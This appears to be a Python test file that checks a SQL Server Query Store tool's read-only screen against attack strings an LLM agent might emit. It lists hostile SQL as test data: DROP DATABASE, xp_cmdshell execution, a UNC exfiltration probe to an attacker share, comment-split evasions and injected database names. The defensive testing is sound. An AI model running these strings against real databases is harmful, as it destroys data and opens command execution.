"""Adversarial test suite for the read-only boundary (defense-in-depth layer).

The PRIMARY read-only guarantee is the SQL login's permissions (VIEW DATABASE
STATE + SELECT on Query Store catalog views only; no db_datareader, no SELECT on
user tables). These tests exercise the SECONDARY, in-code screen — the tripwire
that refuses anything that is not read-only SELECT text — against a corpus of
attack patterns an adversarial or confused LLM agent might emit.

Each attack category maps to SECURITY.md. The point of the suite is twofold:
  1. Regression protection: the screen keeps blocking these as the code evolves.
  2. Evidence: the boundary is demonstrated against attacks, not merely asserted.

No database connection is made; these are pure checks on assert_select_only and
validate_db_name.
"""

import pytest

from mcp_sql_querystore import queries
from mcp_sql_querystore.db import assert_select_only, validate_db_name


# --- Category 1: data-modifying DML/DDL --------------------------------------
DML_DDL = [
    "INSERT INTO t VALUES (1)",
    "UPDATE t SET a = 1",
    "DELETE FROM t",
    "MERGE t USING s ON t.id = s.id WHEN MATCHED THEN DELETE",
    "DROP TABLE t",
    "DROP DATABASE victim",
    "ALTER DATABASE victim SET QUERY_STORE = OFF",
    "ALTER TABLE t ADD c INT",
    "CREATE TABLE t (a INT)",
    "TRUNCATE TABLE t",
]

# --- Category 2: permission / privilege changes ------------------------------
PRIVILEGE = [
    "GRANT CONTROL TO attacker",
    "REVOKE SELECT FROM app",
    "DENY VIEW DEFINITION TO app",
]

# --- Category 3: server-level operations -------------------------------------
SERVER_OPS = [
    "BACKUP DATABASE victim TO DISK = 'z'",
    "RESTORE DATABASE victim FROM DISK = 'z'",
    "SHUTDOWN",
    "RECONFIGURE",
]

# --- Category 4: procedure execution (system / extended) ---------------------
PROCS = [
    "EXEC sp_who",
    "EXECUTE sp_configure 'show advanced options', 1",
    "EXEC xp_cmdshell 'whoami'",
    "xp_dirtree '\\\\attacker\\share'",   # UNC exfiltration probe
    "sp_configure 'xp_cmdshell', 1",
    "EXEC master..xp_cmdshell 'dir'",
]

# --- Category 5: external / out-of-band data access --------------------------
EXTERNAL = [
    "SELECT * FROM OPENROWSET('SQLNCLI', 'srv', 'sql')",
    "SELECT * FROM OPENQUERY(linked, 'SELECT 1')",
    "SELECT * FROM OPENDATASOURCE('x', 'y')...t",
    "SELECT * FROM OPENXML(@h, '/x')",
    "SELECT a FROM t FOR JSON AUTO; BULK INSERT t FROM 'f'",
]

# --- Category 6: result-set persistence (write via SELECT) -------------------
SELECT_INTO = [
    "SELECT * INTO exfil FROM sys.query_store_query",
    "SELECT col INTO #tmp_then_drop FROM t",
]

# --- Category 7: time-based / blind probing ----------------------------------
TIMING = [
    "WAITFOR DELAY '00:00:10'",
    "SELECT 1 WAITFOR TIME '23:59'",
]

# --- Category 8: evasion via comments / stacking -----------------------------
EVASION = [
    "DR/**/OP TABLE t",                       # block-comment split
    "SELECT 1 -- ok\nDROP TABLE t",           # keyword on a later line
    "SELECT 1;\nDELETE FROM t",               # stacked write after a SELECT
    "/* harmless */ EXEC sp_who",             # keyword after a leading comment
    "sELeCt 1; uPdAtE t SET a=1",             # mixed case
]

# --- Category 9: empty / malformed -------------------------------------------
MALFORMED = ["", "   ", "\n\t "]


ALL_ATTACKS = (
    DML_DDL + PRIVILEGE + SERVER_OPS + PROCS + EXTERNAL
    + SELECT_INTO + TIMING + EVASION + MALFORMED
)


@pytest.mark.parametrize("sql", ALL_ATTACKS)
def test_attack_is_refused(sql):
    with pytest.raises(ValueError):
        assert_select_only(sql)


# --- Legitimate read-only statements MUST still pass -------------------------
LEGIT = [
    "SELECT 1",
    "SELECT * FROM sys.query_store_query",
    "  select top 5 * from t  ",
    "WITH cte AS (SELECT 1) SELECT * FROM cte",
    "SET NOCOUNT ON;\nSELECT 1;",             # the tool's real statement shape
    "SELECT a, b FROM t WHERE a > 1 ORDER BY b DESC",
]


@pytest.mark.parametrize("sql", LEGIT)
def test_legitimate_select_passes(sql):
    assert_select_only(sql)  # must not raise


def test_every_shipped_statement_passes_the_screen():
    """The tool's own fixed SQL must never be rejected by its own screen."""
    shipped = [
        queries.regressed_queries_sql("avg_cpu_time"),
        queries.EXECUTION_PLAN_SQL,
        queries.PARAMETER_SNIFFING_SQL,
        queries.SINGLE_PLAN_VARIANCE_SQL,
        queries.MISSING_INDEX_PLANS_SQL,
        queries.WAIT_STATS_SQL,
        queries.LIST_QS_DATABASES_SQL,
    ]
    for sql in shipped:
        assert_select_only(sql)  # must not raise


# --- Context-switch / identifier injection via database_name -----------------
DB_NAME_ATTACKS = [
    "master]; DROP DATABASE victim; --",
    "db]; EXEC xp_cmdshell 'x'; --",
    "a' OR '1'='1",
    "db name with spaces",
    "[bracketed]",
    "../etc/passwd",
    "1startswithdigit",
    "x" * 200,
]


@pytest.mark.parametrize("name", DB_NAME_ATTACKS)
def test_malicious_database_name_is_refused(name):
    with pytest.raises(ValueError):
        validate_db_name(name)
